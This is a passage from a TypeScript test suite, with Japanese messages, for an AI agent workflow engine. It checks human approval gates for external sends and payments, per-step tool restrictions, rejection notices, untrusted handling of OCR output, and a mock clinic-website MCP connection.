    locale: 'ja-JP', compartment: null, inputs: {}, tools: ['test.odd'],
    steps: [{ id: 'work', type: 'agent', instruction: '進める' }],
    constraints: [], limits: { maxSteps: 10, maxTokens: 10_000, timeoutSec: 60 },
  };
  const run = async (origin: 'private' | 'builtin', call: string) => {
    const ctx = setup(DEF, { name: call, args: {} });
    const gaps: ToolGap[] = [];
    (ctx.repo as unknown as { addToolGaps: (t: string, g: ToolGap[]) => Promise<void> }).addToolGaps = async (_t, g) => { gaps.push(...g); };
    const deps = (ctx.engine as unknown as { deps: { registry: ToolRegistry; definitionOrigin: () => Promise<string> } }).deps;
    deps.definitionOrigin = async () => origin;
    deps.registry.register({
      name: 'test.odd', risk: 'read', description: '見本', returns: { properties: { items: { type: 'array', description: '一覧' } } },
      invoke: async () => ({ items: [], unexpected: 1 }),
    });
    await ctx.engine.advance(ctx.run);
    return gaps;
  };
  assert.ok((await run('private', 'gmail.send')).some((g) => g.kind === 'refused' && g.tool === 'gmail.send'), '定義に無い道具を呼んで断られた');
  assert.ok(!(await run('builtin', 'gmail.send')).some((g) => g.kind === 'refused'), '内蔵の業務の断りは数えない');
  assert.ok((await run('builtin', 'test.odd')).some((g) => g.kind === 'returns_mismatch' && g.tool === 'test.odd'), '約束と違う形はどの業務でも数える');
});

test('承認を却下したら、組み立てた送信は実行しない', async () => {
  const { connector, repo } = await runMinutes({ rejectShare: true });
  assert.equal(connector.outbox.filter((o) => o.kind === 'chat').length, 0);
  assert.equal(repo.knowledge.length, 0);
});

test('承認を却下したら、頼んだ人に、判断した人と理由を添えて知らせる（第6.5.5.1節）', async () => {
  const { repo } = await runMinutes({ rejectShare: true });
  const sent = repo.notifications.filter((n) => n.userId === 'u-member' && n.kind === 'failure');
  assert.equal(sent.length, 1);
  assert.match(sent[0]!.title, /^承認されませんでした: /);
  assert.match(sent[0]!.body, /さんが承認しませんでした。\n理由は書かれていません。/);
  assert.equal(sent[0]!.runId, 'r1');
  assert.ok(!repo.notifications.some((n) => n.userId === 'u-member' && n.kind === 'run'), '完了とは知らせない');

  // 理由があれば添える
  const ctx = setup(AG02_MINUTES, { name: 'noop', args: {} });
  (ctx.engine as unknown as { deps: { llm: LlmProvider } }).deps.llm = minutesLlm(ctx.repo);
  const first = await ctx.engine.advance(ctx.run);
  if (first.outcome !== 'awaiting_approval') assert.fail(`承認①で止まらない: ${first.outcome}`);
  await ctx.engine.decideApproval('t', first.approvalId, 'rejected', { id: 'u-admin', roles: ['admin', 'approver'] }, '共有先のスペースが違います');
  assert.match(ctx.repo.notifications.find((n) => n.kind === 'failure')!.body, /理由: 共有先のスペースが違います/);

  // 頼んだ本人が自分で却下したときは知らせない
  const own = setup(AG02_MINUTES, { name: 'noop', args: {} });
  own.repo.jobs = own.repo.jobs.map((j) => ({ ...j, requestedBy: 'u-admin' }));
  (own.engine as unknown as { deps: { llm: LlmProvider } }).deps.llm = minutesLlm(own.repo);
  const mine = await own.engine.advance(own.run);
  if (mine.outcome !== 'awaiting_approval') assert.fail(`承認①で止まらない: ${mine.outcome}`);
  await own.engine.decideApproval('t', mine.approvalId, 'rejected', { id: 'u-admin', roles: ['admin', 'approver'] }, null);
  assert.ok(!own.repo.notifications.some((n) => n.kind === 'failure'), '自分で却下したら知らせない');
});

test('段がツールを宣言していれば、その段ではそれ以外を呼ばせない（第9.2.7節）', async () => {
  const DEF: AgentDefinition = {
    schemaVersion: 1, id: 'scoped', version: 1, name: 'テスト', category: 'test', description: 'テスト',
    locale: 'ja-JP', compartment: null, inputs: {}, tools: ['tasks.create', 'knowledge.search'],
    steps: [{ id: 'read', type: 'agent', instruction: '調べる', tools: ['knowledge.search'] }],
    constraints: [], limits: { maxSteps: 10, maxTokens: 10_000, timeoutSec: 60 },
  };
  const { repo, engine, run } = setup(DEF, { name: 'tasks.create', args: { title: '先走り' } });
  repo.settings.automation.writeInternal = 'allow';
  await engine.advance(run);
  const r = (repo.steps[0]!.output as { tools: { error?: string }[] }).tools[0]!;
  assert.match(String(r.error), /この段（read）では使えないツールです/);
  assert.equal(repo.audits.filter((a) => a.action === 'tool.invoke' && a.targetId === 'tasks.create').length, 0, '実行していない');
  const registry = new ToolRegistry();
  for (const t of BUILTIN_TOOLS) registry.register(t);
  assert.throws(() => validateDefinition({ ...DEF, steps: [{ id: 'x', type: 'agent', instruction: 'x', tools: ['chat.post'] }] }, registry),
    /定義のツールに無いもの/);
});

test('推論に今日の日付（日本時間）を渡す（第9.3.2節）', async () => {
  const seen: string[] = [];
  const { engine, run } = setup(SHARE_DEF, { name: 'noop', args: {} });
  (engine as unknown as { deps: { llm: LlmProvider } }).deps.llm = {
    name: 'see', async complete(req: LlmRequest) { seen.push(req.messages.map((m) => m.content).join('\n')); return { text: 'ok', tokensUsed: 1 }; },
  };
  await engine.advance(run);
  assert.ok(seen[0]!.includes(`今日は ${todayJst()}`));
  assert.match(todayJst(new Date('2026-09-25T20:00:00Z')), /^2026年9月26日（土）$/, '日本時間の日付と曜日');
});

test('操作の確認を、業務の言葉で出す（ツール名・JSON・ID を出さない）', async () => {
  const DEF: AgentDefinition = {
    schemaVersion: 1, id: 'confirm', version: 1, name: 'テスト', category: 'test', description: 'テスト',
    locale: 'ja-JP', compartment: null, inputs: {}, tools: ['tasks.create'],
    steps: [{ id: 'do', type: 'agent', instruction: '登録する' }],
    constraints: [], limits: { maxSteps: 10, maxTokens: 10_000, timeoutSec: 60 },
  };
  const { repo, engine, run } = setup(DEF, { name: 'tasks.create', args: { title: '見積書を送る', due: '2026-09-29' } });
  const r = await engine.advance(run);
  if (r.outcome !== 'awaiting_approval') assert.fail(r.outcome);
  const present = repo.approvals.find((a) => a.id === r.approvalId)!.present;
  assert.match(present, /\*\*ToDo を登録します\*\*: 見積書を送る（期限 2026年9月29日）/);
  assert.doesNotMatch(present, /tasks\.create|\{"/);
});

test('ツールの呼び出しを業務の言葉にする（知らないツールは ID を出さない）', () => {
  assert.equal(jpDate('2026-09-29'), '2026年9月29日');
  assert.equal(jpDate('2026-09-30T10:00:00+09:00'), '2026年9月30日 10:00');
  assert.equal(describeCall({ name: 'tasks.complete', args: { taskId: 'abc' } }), '**ToDo を完了にします**');
  assert.equal(describeCall({ name: 'gmail.send', args: { to: ['a@x.example'], cc: [], subject: '件', body: '本文' } }),
    '**メールを送ります**: 宛先 a@x.example／件名「件」\n> 本文');
  const unknown = describeCall({ name: 'x.do', args: { fileId: 'secret-id', title: '報告' } }, { helpText: () => '報告を作ります。社外へは出しません' });
  assert.equal(unknown, '**報告を作ります**: 報告');
  assert.equal(describeCall({ name: 'x.send', args: { body: '切れる文' }, shown: '宛先: a@x.example\n\n本文', notes: ['返事を待ちます'] }, { helpText: () => '送ります。確認の後です' }),
    '**送ります**\n宛先: a@x.example\n\n本文\n\n- 返事を待ちます', '承認の前に確かめた中身は、知らないツールでも必ず出す');
});

test('社外への送信とお金の確定は、承認の前に確かめた中身（宛先・金額・本文）を承認の画面に出す（第9.3.3節）', () => {
  // 宛先と本文を引数から出すもの（確かめた中身を作らない）
  const fromArgs = new Set(['gmail.send', 'calendar.create', 'calendar.update', 'calendar.cancel', 'drive.share']);
  const checked = BUILTIN_TOOLS.filter((t) => t.prepare && ['external-send', 'financial'].includes(t.risk) && !fromArgs.has(t.name));
  assert.ok(checked.length >= 10, `確かめるツールが少なすぎます: ${checked.map((t) => t.name).join('、')}`);
  for (const t of checked) {
    assert.ok(describeCall({ name: t.name, args: {}, shown: '確かめた中身' }, { helpText: () => t.helpText }).includes('確かめた中身'), `${t.name} の確かめた中身が、承認の画面に出ません`);
  }
});

test('承認の権限が無いときの知らせは、権限を日本語の名前で出す', () => {
  assert.match(new ApprovalForbiddenError('a1', { approverRole: ['admin', 'approver'], approverUserId: null }).message, /必要な権限: 管理者・承認者/);
});

test('ほかの実行の成果物と、Google から読んだ記録で作った議事録の扱い', async () => {
  const { repo } = await runMinutes();
  // 同じ実行で呼び直しても増えない（ワーカーが落ちて手順をやり直した場合）
  const tool = BUILTIN_TOOLS.find((t) => t.name === 'knowledge.register')!;
  const base = {
    tenantId: 't', userId: 'u-member', runId: 'r1', compartment: null,
    repo: repo as unknown as Repository, connector: new MockWorkspaceConnector(), files: new MemoryFileStore(),
    approvalsAhead: 0,
  };
  await tool.invoke({ artifactId: repo.artifacts[0]!.id }, base);
  assert.equal(repo.knowledge.length, 1, '1 回の実行で 1 件');

  const other = await tool.invoke({ artifactId: repo.artifacts[0]!.id }, { ...base, runId: 'r2' }) as { registered: boolean; reason: string };
  assert.equal(other.registered, false, 'ほかの実行の成果物は登録しない');

  const noCtx = await tool.invoke({ artifactId: repo.artifacts[0]!.id }, { ...base, approvalsAhead: undefined }) as { registered: boolean };
  assert.equal(noCtx.registered, false, '実行エンジンの外からは登録しない');

  // Google の権限を持つ読み取りのツールを呼んでいれば、Google 由来として記録する
  repo.knowledge = [];
  repo.steps.push({ id: 'g', runId: 'r1', seq: 0, stepId: 'fetch', kind: 'agent', status: 'succeeded', input: null,
    output: { tools: [{ name: 'meet.transcript', risk: 'read', result: {} }] }, startedAt: '2026-01-01T00:00:00Z', endedAt: null });
  await tool.invoke({ artifactId: repo.artifacts[0]!.id }, { ...base, isGoogleTool: (n) => n === 'meet.transcript' });
  assert.equal(repo.knowledge[0]?.googleDerived, true);
});

test('承認待ちになったら、判断できる人に知らせる（仕様書 第6.5.5.1節）', async () => {
  const { repo, engine, run } = setup(SHARE_DEF, { name: 'chat.post', args: { text: '共有します' } });
  const res = await engine.advance(run);
  assert.equal(res.outcome, 'awaiting_approval');
  const notes = repo.notifications.filter((n) => n.kind === 'approval');
  assert.deepEqual(notes.map((n) => n.userId), ['u-admin'], '承認のロールを持つ人だけに知らせる');
  assert.equal(notes[0]!.title, '承認をお願いします: テスト');
  assert.equal(notes[0]!.runId, 'r1');
});

test('実行が終わったら依頼した本人に知らせ、失敗も知らせる', async () => {
  const done = setup(SHARE_DEF, { name: 'chat.post', args: { text: '共有' } });
  const first = await done.engine.advance(done.run);
  if (first.outcome !== 'awaiting_approval') assert.fail('承認待ちにならない');
  await done.engine.decideApproval('t', first.approvalId, 'approved', { id: 'u-admin', roles: ['admin', 'approver'] }, null);
  await done.engine.advance({ ...(await done.repo.getRun('t', 'r1'))!, status: 'running' });
  const finished = done.repo.notifications.filter((n) => n.userId === 'u-member');
  assert.deepEqual(finished.map((n) => n.kind), ['run']);
  assert.equal(finished[0]!.title, '業務が終わりました: テスト');

  // 失敗したときは種類 failure で知らせる
  const failed = setup({ ...SHARE_DEF, id: 'fail-test' }, { name: 'chat.post', args: { text: '共有します' } });
  failed.repo.settings.agents = { disabled: ['fail-test'] };
  assert.equal((await failed.engine.advance(failed.run)).outcome, 'failed');
  assert.deepEqual(failed.repo.notifications.map((n) => n.kind), ['failure']);
});

test('本人が受け取らない種類は作らず、業務自身が知らせた実行には完了を重ねない', async () => {
  const off = setup(SHARE_DEF, { name: 'chat.post', args: { text: '共有します' } });
  off.repo.userSettings.notifications.kinds.approval = false;
  await off.engine.advance(off.run);
  assert.equal(off.repo.notifications.length, 0, '切った種類は画面内にも作らない');

  const brief = setup(SHARE_DEF, { name: 'chat.post', args: { text: '共有します' } });
  brief.repo.notifications.push({
    id: 'n-brief', tenantId: 't', userId: 'u-member', kind: 'brief', title: '今週のブリーフ',
    body: '', runId: 'r1', readAt: null, createdAt: new Date().toISOString(),
  });
  const gate = await brief.engine.advance(brief.run);
  if (gate.outcome !== 'awaiting_approval') assert.fail('承認待ちにならない');
  await brief.engine.decideApproval('t', gate.approvalId, 'approved', { id: 'u-admin', roles: ['admin', 'approver'] }, null);
  await brief.engine.advance({ ...(await brief.repo.getRun('t', 'r1'))!, status: 'running' });
  assert.equal(brief.repo.notifications.filter((n) => n.kind === 'run').length, 0, '週次ブリーフが 2 通にならない');
});

test('image.read_text は、推論が無ければ読み取れないと明示する（Q-56）', async () => {
  const repo = new MemoryRepo();
  const files = new MemoryFileStore();
  const tool = BUILTIN_TOOLS.find((t) => t.name === 'image.read_text')!;
  const png = new Uint8Array([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 1, 2, 3]);
  const meta = await saveFile(repo as unknown as Repository, files, {
    tenantId: 't', ownerUserId: 'u-member', name: 'shashin.png', kind: 'png', bytes: png,
    origin: 'upload', runId: 'r1',
  });
  const base = {
    tenantId: 't', userId: 'u-member', runId: 'r1', compartment: null,
    repo: repo as unknown as Repository, connector: new MockWorkspaceConnector(), files,
  };

  // 鍵が無い環境。読めなかったことを「何も書いていない」と取り違えさせない
  const without = await tool.invoke({ fileId: meta.id }, base) as { available: boolean; reason: string };
  assert.equal(without.available, false);
  assert.match(without.reason, /読み取る準備ができていません/);

  // 推論があれば読み取る。結果は「読み取り結果」として返す
  const read = await tool.invoke({ fileId: meta.id }, {
    ...base, ocr: async (r) => `読み取り: ${r.mimeType} ${r.bytes.length} バイト`,
  }) as { available: boolean; text: string; untrusted: boolean; note: string };
  assert.equal(read.available, true);
  assert.equal(read.untrusted, true, '取り出した中身はデータであり指示ではない');
  assert.match(read.text, /image\/png/);
  assert.match(read.note, /原本で確かめて/);

  // ほかの人のファイルは読まない
  const other = await tool.invoke({ fileId: meta.id }, { ...base, userId: 'u-admin' }) as { available: boolean };
  assert.equal(other.available, false);
});

test('pdf.extract は、文字の無いページだけを読み取りへ送る（第9.4.1節、Q-56）', async () => {
  // 1 ページ目に文字、2 ページ目は図形だけ（スキャンした紙に相当）の PDF を作る
  const { PDFDocument, StandardFonts } = await import('pdf-lib');
  const doc = await PDFDocument.create();
  const font = await doc.embedFont(StandardFonts.Helvetica);
  doc.addPage([300, 200]).drawText('page one', { x: 20, y: 100, size: 12, font });
  doc.addPage([300, 200]).drawRectangle({ x: 20, y: 20, width: 100, height: 60 });
  const bytes = await doc.save();

  const repo = new MemoryRepo();
  const files = new MemoryFileStore();
  const meta = await saveFile(repo as unknown as Repository, files, {
    tenantId: 't', ownerUserId: 'u-member', name: 'scan.pdf', kind: 'pdf', bytes,
    origin: 'upload', runId: 'r1',
  });
  const tool = BUILTIN_TOOLS.find((t) => t.name === 'pdf.extract')!;
  const base = {
    tenantId: 't', userId: 'u-member', runId: 'r1', compartment: null,
    repo: repo as unknown as Repository, connector: new MockWorkspaceConnector(), files,
  };

  // 推論が無い環境では読み取らず、その旨を返す
  const without = await tool.invoke({ fileId: meta.id }, base) as { textlessPages: number[]; note: string };
  assert.deepEqual(without.textlessPages, [2]);
  assert.match(without.note, /読み取りの準備ができていません/);

  // 推論があれば、読めなかったページだけを PDF のまま送る
  const sent: { mimeType: string; pages: number }[] = [];
  const read = await tool.invoke({ fileId: meta.id }, {
    ...base,
    ocr: async (r) => {
      sent.push({ mimeType: r.mimeType, pages: (await extractPdfText(r.bytes)).pageCount });
      return '［読み取り］領収書 1,000 円';
    },
  }) as { readPages: number[]; readText: string; note: string; pages: { page: number; text: string }[] };

  assert.deepEqual(sent, [{ mimeType: 'application/pdf', pages: 1 }], '送るのは読めなかった 1 ページだけ');
  assert.deepEqual(read.readPages, [2]);
  assert.equal(read.readText, '［読み取り］領収書 1,000 円');
  assert.match(read.note, /原本で確かめて/);
  assert.match(read.pages[0]?.text ?? '', /page one/, '取り出せた文字はそのまま返す');
});

/** 登録簿から `docs.create` を引く。 */
function docsCreateTool() {
  return BUILTIN_TOOLS.find((t) => t.name === 'docs.create')!;
}

// ─── 人に判断を求めるのは社外とお金だけ（仕様書 第9.4.0節、ADR-0028） ─────────────

test('人の判断が要るかは、社外に出るか・お金の確定か・会社の設定で決まる', () => {
  const registry = new ToolRegistry();
  for (const t of BUILTIN_TOOLS) registry.register(t);
  registry.register({ name: 'invoice.finalize', risk: 'financial', activityLabel: '', description: '', invoke: async () => null });
  const allow = { writeInternal: 'allow' as const, perAgent: {} };
  const strict = { writeInternal: 'require' as const, perAgent: {} };
  assert.equal(needsHuman([], registry, allow, 'x'), false, '行うことが無ければ通る');
  assert.equal(needsHuman([{ name: 'tasks.create' }], registry, allow, 'x'), false, '社内への書き込みは既定で通る');
  assert.equal(needsHuman([{ name: 'tasks.create' }], registry, strict, 'x'), true, '会社が「承認が必要」にしていれば人に回す');
  assert.equal(needsHuman([{ name: 'chat.post', internal: true }], registry, allow, 'x'), false, '社内だけと確かめた投稿は通る');
  assert.equal(needsHuman([{ name: 'chat.post' }], registry, allow, 'x'), true, '確かめられなかった投稿は社外とみなす');
  assert.equal(needsHuman([{ name: 'gmail.send', internal: true }], registry, allow, 'x'), true, 'メールは確かめる手段を持たず、常に人');
  assert.equal(needsHuman([{ name: 'invoice.finalize', internal: true }], registry, allow, 'x'), true, 'お金の確定は常に人');
  assert.equal(needsHuman([{ name: 'unknown.tool' }], registry, allow, 'x'), true, '知らないツールは人に回す');
});

test('社外の人が入れないスペースへの投稿は、承認の段を自動で通って投稿する（第9.3.3節）', async () => {
  const { repo, connector, engine, run } = setup(SHARE_DEF, { name: 'chat.post', args: { space: '営業部', text: '共有します' } });
  repo.settings.automation = { writeInternal: 'allow', perAgent: {} };
  connector.chat.findSpace = async () => ({ space: 'spaces/SALES', displayName: '営業部', external: false });
  // メンバーを確かめ、会社の外の人も Google のグループもいないと分かったときだけ社内（第16.7.12.1節）
  connector.chat.members = async () => ({ humans: 4, googleGroups: 0, external: 0, present: [], absent: [], unknown: [] });
  const res = await engine.advance(run);
  assert.equal(res.outcome, 'completed');
  assert.equal(repo.approvals.length, 0, '承認トレイには出さない');
  assert.equal(connector.outbox.filter((m) => m.kind === 'chat').length, 1, '記録どおり 1 回だけ投稿する');
  const gate = repo.steps.find((s) => s.kind === 'approval')!;
  assert.equal(gate.status, 'succeeded');
  assert.equal((gate.output as { reason?: string }).reason, AUTO_PASS_REASON, '実行の詳細に「自動で通過」と残す');
  assert.ok(repo.audits.some((a) => a.action === 'approval.auto'));
});

test('社外の人が入れるスペースや、分からないスペースへの投稿は、人の承認を待つ', async () => {
  for (const external of [true, null]) {
    const { repo, connector, engine, run } = setup(SHARE_DEF, { name: 'chat.post', args: { space: '取引先', text: '共有します' } });
    repo.settings.automation = { writeInternal: 'allow', perAgent: {} };
    connector.chat.findSpace = async () => ({ space: 'spaces/EXT', displayName: '取引先', external });
    assert.equal((await engine.advance(run)).outcome, 'awaiting_approval', `external: ${external}`);
    assert.equal(connector.outbox.length, 0);
  }
});

test('行えない操作があれば、社内だけでも自動で通さず人に回す（欠けたまま終わらせない）', async () => {
  const { repo, connector, engine, run } = setup(SHARE_DEF, { name: 'chat.post', args: { space: '無い部', text: '共有します' } });
  repo.settings.automation = { writeInternal: 'allow', perAgent: {} };
  connector.chat.findSpace = async () => ({ reason: '「無い部」という名前のチャットのスペースが見つかりません' });
  assert.equal((await engine.advance(run)).outcome, 'awaiting_approval');
});

/** 呼ばれた順に、決めた応答を返す推論（往復ごとに言い直す推論を再現する）。 */
function scriptedLlm(replies: { name: string; args: Record<string, unknown> }[][]): LlmProvider & { prompts: string[] } {
  let i = 0;
  const prompts: string[] = [];
  return {
    name: 'scripted',
    prompts,
    async complete(req: LlmRequest) {
      prompts.push(String(req.messages.at(-1)?.content ?? ''));
      const calls = replies[Math.min(i++, replies.length - 1)] ?? [];
      return { text: calls.length > 0 ? calls.map((c) => '```tool\n' + JSON.stringify(c) + '\n```').join('\n') : '終わりました。', tokensUsed: 5 };
    },
  };
}

/** 決めた応答の推論で、共有の業務を動かす。 */
function scriptedShare(def: AgentDefinition, replies: Parameters<typeof scriptedLlm>[0]) {
  const { repo, connector, run } = setup(def, { name: 'chat.post', args: {} });
  repo.settings.automation = { writeInternal: 'allow', perAgent: {} };
  connector.chat.findSpace = async (_p, input) => (input === '無い部'
    ? { reason: '「無い部」という名前のチャットのスペースが見つかりません' }
    : { space: 'spaces/SALES', displayName: '営業部', external: false });
  // メンバーを確かめ、会社の外の人も Google のグループもいないと分かったときだけ社内（第16.7.12.1節）
  connector.chat.members = async () => ({ humans: 4, googleGroups: 0, external: 0, present: [], absent: [], unknown: [] });
  const registry = new ToolRegistry();
  for (const t of BUILTIN_TOOLS) registry.register(t);
  const llm = scriptedLlm(replies);
  const engine = new RunEngine({
    repo: repo as unknown as Repository, registry, connector, files: new MemoryFileStore(), resolveDefinition: () => def, llm,
  });
  return { repo, connector, run, engine, llm };
}

test('組み立てで同じスペースへの投稿を言い直したら、後のものだけを記録する（投稿を 2 重にしない。2026-09-26）', async () => {
  const { connector, run, engine } = scriptedShare(SHARE_DEF, [
    [], // 準備の段（ツールを使わない）
    // 組み立て 1 往復目: 見つからない先への投稿と、リンク無しの投稿
    [{ name: 'chat.post', args: { space: '無い部', text: 'x' } }, { name: 'chat.post', args: { space: '営業部', text: 'リンク無し' } }],
    // 2 往復目: リンク付きで言い直す
    [{ name: 'chat.post', args: { space: '営業部', text: 'リンク付き' } }],
    [],
  ]);
  assert.equal((await engine.advance(run)).outcome, 'completed', '言い直して行えるようになったので、自動で通る');
  const posts = connector.outbox.filter((m) => m.kind === 'chat');
  assert.equal(posts.length, 1, '1 回だけ投稿する');
  assert.equal((posts[0]!.body as { text: string }).text, 'リンク付き', '後の言い直しを使う');
});

test('段が必ず呼ぶツールを呼ばずに終えようとしたら、一度だけ促す（第9.2.7節。2026-09-26 の呼び忘れ）', async () => {
  const def: AgentDefinition = {
    ...SHARE_DEF, id: 'share-required', tools: ['chat.post', 'knowledge.register'],
    steps: SHARE_DEF.steps.map((s) => (s.id === 'share' ? { ...s, required: ['chat.post', 'knowledge.register'] } : s)),
  };
  const { repo, run, engine, llm } = scriptedShare(def, [
    [],
    [{ name: 'chat.post', args: { space: '営業部', text: '共有します' } }],
    [], // 登録を呼ばずに終えようとする
    [{ name: 'knowledge.register', args: { artifactId: 'none' } }],
    [],
  ]);
  await engine.advance(run);
  assert.ok(llm.prompts.some((p) => p.includes('必ず呼ぶツールを、まだ呼んでいません: knowledge.register')), '呼ぶよう促す');
  const gate = repo.steps.find((s) => s.stepId === 'gate')!;
  assert.deepEqual(((gate.input as { toolCalls: { name: string }[] }).toolCalls).map((c) => c.name), ['chat.post', 'knowledge.register']);
});

test('段が必ず呼ぶツールは、その段で使えるツールでなければ定義を拒む', () => {
  const registry = new ToolRegistry();
  for (const t of BUILTIN_TOOLS) registry.register(t);
  const bad: AgentDefinition = { ...SHARE_DEF, steps: SHARE_DEF.steps.map((s) => (s.id === 'share' ? { ...s, required: ['gmail.send'] } : s)) };
  assert.throws(() => validateDefinition(bad, registry), /必ず呼ぶツール/);
});

test('業務の名前: 削除した業務でも ID をそのまま出さない（仕様書 第6.2.5節）', () => {
  assert.equal(agentDisplayName('Slack に投稿', 'skill.slack-post:slack-post', '古い名前'), 'Slack に投稿');
  // 定義が無ければ、依頼のときに残した名前
  assert.equal(agentDisplayName(undefined, 'skill.slack-post:slack-post', 'Slack に投稿'), 'Slack に投稿');
  // 移行 078 より前の依頼は、削除したことが分かる形にする
  assert.equal(agentDisplayName(undefined, 'skill.slack-post:slack-post', null), '削除した業務（slack-post）');
  assert.equal(agentDisplayName(null, ''), '不明な業務');
});

test('道具を選ぶ係には、頼みを先頭に渡す（長いこれまでの話で頼みが切れないように）', async () => {
  const { selectionRequest } = await import('../src/index.js');
  const text = selectionRequest('利用者の依頼に答えるため、必要なものを読む。'.repeat(80), { context: '## いまの状況\n- サイトのお知らせの話'.repeat(300), request: 'Slack の #general の最近のやり取りをまとめて' }, '');
  assert.ok(text.startsWith('頼み: Slack の #general の最近のやり取りをまとめて'), '頼みが先頭');
  assert.match(text, /この段で行うこと:\n利用者の依頼に答えるため/, '長い話のあとの、段の指示も切らない（第20.2.7節）');
});

// ---- 1 本の会話の段（仕様書 第48章、ADR-0149） ----

test('相手の JSON Schema を窓口に渡せる形に整え、元の定義で引数を確かめる', () => {
  const schema = {
    $schema: 'https://json-schema.org/draft/2020-12/schema', type: 'object', additionalProperties: false,
    properties: {
      postId: { type: 'integer', exclusiveMinimum: 0 },
      intent: { type: 'string', enum: ['publish', 'update'] },
      changes: { type: 'object', properties: { title: { type: 'string', maxLength: 10 }, expiration: { type: 'object', properties: { expiresAt: { anyOf: [{ type: 'string' }, { type: 'null' }] } }, required: ['expiresAt'] } } },
    },
    required: ['postId', 'intent'],
  };
  const clean = sanitizeSchema(schema);
  assert.equal(clean['$schema'], undefined);
  assert.equal(clean['additionalProperties'], undefined);
  const changes = (clean['properties'] as Record<string, Record<string, unknown>>)['changes']!;
  assert.ok((changes['properties'] as Record<string, unknown>)['expiration'], '入れ子を落とさない');
  assert.deepEqual(checkJsonArgs(schema, { postId: 3, intent: 'publish', changes: { title: '休診', expiration: { expiresAt: null } } }), []);
  assert.ok(checkJsonArgs(schema, { intent: 'x' }).some((p) => p.includes('postId が要ります')));
  assert.ok(checkJsonArgs(schema, { postId: 0, intent: 'publish' }).some((p) => p.includes('より大きい')));
  assert.ok(checkJsonArgs(schema, { postId: 1, intent: 'publish', changes: { title: 'とても長い題名を付けました' } }).some((p) => p.includes('10 字まで')));
  assert.ok(checkJsonArgs(schema, { postId: 1, intent: 'publish', changes: { expiration: {} } }).some((p) => p.includes('changes.expiration.expiresAt が要ります')), '入れ子の必須も見る');
  assert.equal(fromWireName(toWireName('clinic-site.confirm_notice_change'), ['clinic-site.confirm_notice_change']), 'clinic-site.confirm_notice_change');
});

test('推論が道具の呼び出しに付けた考えの署名を、次の依頼でそのまま返す（返さないと Gemini は 400 で断る）', async () => {
  const { openAiToolBody, openAiToolCalls } = await import('../src/index.js');
  const got = openAiToolCalls({ content: '', tool_calls: [{ id: 'c1', function: { name: 'clinic-site__get_guide', arguments: '{"x":1}' }, extra_content: { google: { thought_signature: 'SIG' } } }] }, ['clinic-site.get_guide']);
  assert.deepEqual(got.toolCalls[0], { id: 'c1', name: 'clinic-site.get_guide', args: { x: 1 }, extra: { google: { thought_signature: 'SIG' } } });
  const body = openAiToolBody({ tier: 'standard', tools: [], messages: [{ role: 'assistant', content: '', toolCalls: got.toolCalls }, { role: 'tool', toolCallId: 'c1', content: '{}' }] });
  const sent = (body.messages[0] as { tool_calls: { extra_content?: unknown; function: { name: string } }[] }).tool_calls[0]!;
  assert.deepEqual(sent.extra_content, { google: { thought_signature: 'SIG' } });
  assert.equal(sent.function.name, 'clinic-site__get_guide');
});

/** 医院のサイトの MCP のような接続（準備・見直し・確定）を、道具の答えを決めた見本で動かす。 */
function conversationWorld(
  replies: { text?: string; calls: { name: string; args: Record<string, unknown> }[] }[],
  opts: { input?: Record<string, unknown>; fileSendFetch?: typeof fetch; files?: Record<string, Uint8Array>; noSchema?: boolean } = {},
) {
  const sent: { name: string; args: Record<string, unknown> }[] = [];
  const client: McpClient = {
    async listTools() { return { ok: true as const, tools: [] }; },
    async callTool(_u, name, args) {
      sent.push({ name, args });
      const text = name === 'prepare_notice_change' ? JSON.stringify({ confirmationToken: 'a'.repeat(64) })
        : name === 'review_notice_change' ? JSON.stringify({ current: { title: '休診' }, proposed: { title: '年末年始の休診' }, changedFields: ['title'], urlChangeWarning: '' })
        : JSON.stringify({ ok: true, url: 'https://site.example/notice/1' });
      return { ok: true as const, text, truncated: false };
    },
  };
  const conn: TenantConnection = {
    tenantId: 't', id: 'clinic-site', name: '医院のサイト', description: '', transport: 'http', url: 'https://mcp.site.example/mcp', auth: { type: 'none' },
    tools: applyReviewedRoles([
      { name: 'prepare_notice_change', description: '予定を作り確認トークンを返す', risk: 'external-send', role: 'prepare',
        inputSchema: { type: 'object', properties: { postId: { type: 'integer' }, changes: { type: 'object', properties: { title: { type: 'string' } } } }, required: ['postId'] } },
      { name: 'review_notice_change', description: '予定の中身を返す', risk: 'external-send', role: 'review',
        inputSchema: { type: 'object', properties: { confirmationToken: { type: 'string' } }, required: ['confirmationToken'] } },
      { name: 'confirm_notice_change', description: 'トークンで適用する。利用者の了承を得てから呼ぶ', risk: 'external-send', role: 'commit',
        inputSchema: { type: 'object', properties: { confirmationToken: { type: 'string' } }, required: ['confirmationToken'] } },
    ]),
    profile: { summary: '医院のサイトのお知らせの作成と公開', site: true, generatedAt: '', reviewedAt: 'x' },
    origin: 'manual', createdBy: 'u', createdAt: '', updatedAt: '',
  };
  // 元の定義を持たない接続（取り直す前に登録したもの）。簡単な形の定義だけを持ち、その写しが違っている
  if (opts.noSchema) conn.tools = conn.tools.map(({ inputSchema: _drop, ...t }) => ({ ...t, args: { properties: { postId: { type: 'string', description: '' } }, required: ['postId'] } }));
  const def = connectionAgent(conn, new Set(conn.tools.map((t) => `clinic-site.${t.name}`)))!;
  const registry = new ToolRegistry();
  for (const t of BUILTIN_TOOLS) registry.register(t);
  const tenantRegistry = registry.extend(connectorTools(conn, client));
  const requests: LlmToolRequest[] = [];
  let i = 0;
  const llm: LlmProvider = {
    name: 'scripted-tools',
    async complete() { return { text: '終わりました', tokensUsed: 1 }; },
    async completeTools(req: LlmToolRequest) {
      requests.push(structuredClone(req));
      const r = replies[Math.min(i++, replies.length - 1)]!;
      return { text: r.text ?? '', tokensUsed: 5, toolCalls: r.calls.map((c, k) => ({ id: `c${i}_${k}`, name: c.name, args: c.args })) };
    },
  };
  const repo = new MemoryRepo();
  repo.settings.automation = { writeInternal: 'allow', perAgent: {} };
  repo.connections.push(conn);
  const files = new MemoryFileStore();
  for (const [k, v] of Object.entries(opts.files ?? {})) void files.put('t', k, v);
  const engine = new RunEngine({
    repo: repo as unknown as Repository, llm, registry: tenantRegistry, connector: new MockWorkspaceConnector(), files,
    resolveDefinition: () => def, ...(opts.fileSendFetch ? { fileSendFetch: opts.fileSendFetch } : {}),
  });
  const now = new Date().toISOString();
